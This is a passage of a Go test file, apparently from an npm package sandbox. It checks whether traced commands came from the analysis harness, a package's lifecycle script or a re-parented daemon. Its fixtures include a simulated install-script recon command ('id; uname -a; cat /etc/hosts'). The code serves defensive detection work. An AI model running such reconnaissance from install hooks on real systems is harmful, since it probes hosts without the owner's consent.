				execTrace(6, 1, "/", "/usr/bin/mkdir", "mkdir", "-p", "/home/dev/.aws"),
				execTrace(10, 1, "/app", "/usr/local/bin/node", "node", "/usr/local/bin/npm", "install"),
				execTrace(43, 10, "/app/node_modules/@scope/pkg", "/bin/sh", "sh", "-c", "id; uname -a; cat /etc/hosts"),
				// The package's recon from its lifecycle script.
				execTrace(44, 43, "/app/node_modules/@scope/pkg", "/usr/bin/id", "id"),
				execTrace(45, 43, "/app/node_modules/@scope/pkg", "/usr/bin/uname", "uname", "-a"),
				execTrace(46, 43, "/app/node_modules/@scope/pkg", "/usr/bin/cat", "cat", "/etc/hosts"),
				// A double-forked daemon re-parented to PID 1, later: the window is closed.
				execTrace(60, 1, "/", "/usr/bin/id", "id"),
				execTrace(61, 1, "/", "/usr/bin/uname", "uname", "-a"),
				execTrace(62, 1, "/", "/usr/bin/cat", "cat", "/etc/hosts"),
			)
			dir := t.TempDir()
			if err := os.WriteFile(filepath.Join(dir, "package-name.txt"), []byte("@scope/pkg\n"), 0600); err != nil {
				t.Fatal(err)
			}
			raw.LogDir = dir
			commands := execveCommands(raw)
			a := newAttributor(raw, commands)
			owners := map[int32]string{}
			for _, c := range a.attributeCommands(commands) {
				owners[c.Pid] = c.Owner
			}
			for _, pid := range []int32{3, 4, 5} {
				if owners[pid] != ownerHarness {
					t.Errorf("entrypoint recon pid %d owner = %q, want harness", pid, owners[pid])
				}
			}
			for _, pid := range []int32{44, 45, 46} {
				if owners[pid] != ownerPackage {
					t.Errorf("the package's recon pid %d owner = %q, want package", pid, owners[pid])
				}
			}
			for _, pid := range []int32{60, 61, 62} {
				if owners[pid] == ownerHarness {
					t.Errorf("a re-parented daemon's recon pid %d must not be the harness", pid)
				}
			}
		})
	}
}

// A package that gets in before the entrypoint's recon ran cannot exist, but if the
// trace shows one anyway (a different first exec), the window is closed on it.
func TestEntrypointReconWindowClosesOnTheFirstOtherExec(t *testing.T) {
	raw := rawLogs{PackageSpec: "/samples/x.tgz"}
	raw.Trace = append(raw.Trace,
		execTrace(1, 0, "/", "/bin/sh", "/bin/sh", "/entrypoint.sh"),
		execTrace(2, 1, "/", "/usr/bin/touch", "touch", "/tmp/.dast-start"),
		execTrace(3, 1, "/", "/bin/sh", "sh", "-c", "sleep 1"),
		execTrace(4, 1, "/", "/usr/bin/id", "id"),
	)
	commands := execveCommands(raw)
	a := newAttributor(raw, commands)
	for _, c := range a.attributeCommands(commands) {
		if c.Pid == 4 && c.Owner == ownerHarness {
			t.Error("`id` after another exec must not be the entrypoint's")
		}
	}
}

// The recon commands are in entrypoint.sh, in this order, before anything else but
// the start marker; entrypointReconSteps follows it.
func TestEntrypointReconStepsMatchEntrypoint(t *testing.T) {
	src, err := os.ReadFile("../../sandbox/entrypoint.sh")
	if err != nil {
		t.Fatal(err)
	}
	var commands []string
	for _, line := range strings.Split(string(src), "\n") {
		trimmed := strings.TrimSpace(line)
		if strings.HasPrefix(trimmed, "#") || trimmed == "" {
			continue
		}
		if strings.HasPrefix(trimmed, "(") {
			inner := strings.TrimPrefix(trimmed, "(")
			inner = inner[:strings.Index(inner, " >")]
			commands = append(commands, inner)
		}
		if strings.HasPrefix(trimmed, "mkdir -p") {
			break
		}
	}
	if !reflect.DeepEqual(commands, entrypointReconSteps) {
		t.Fatalf("entrypoint.sh leading recon commands = %q, extractor expects %q", commands, entrypointReconSteps)
	}
}
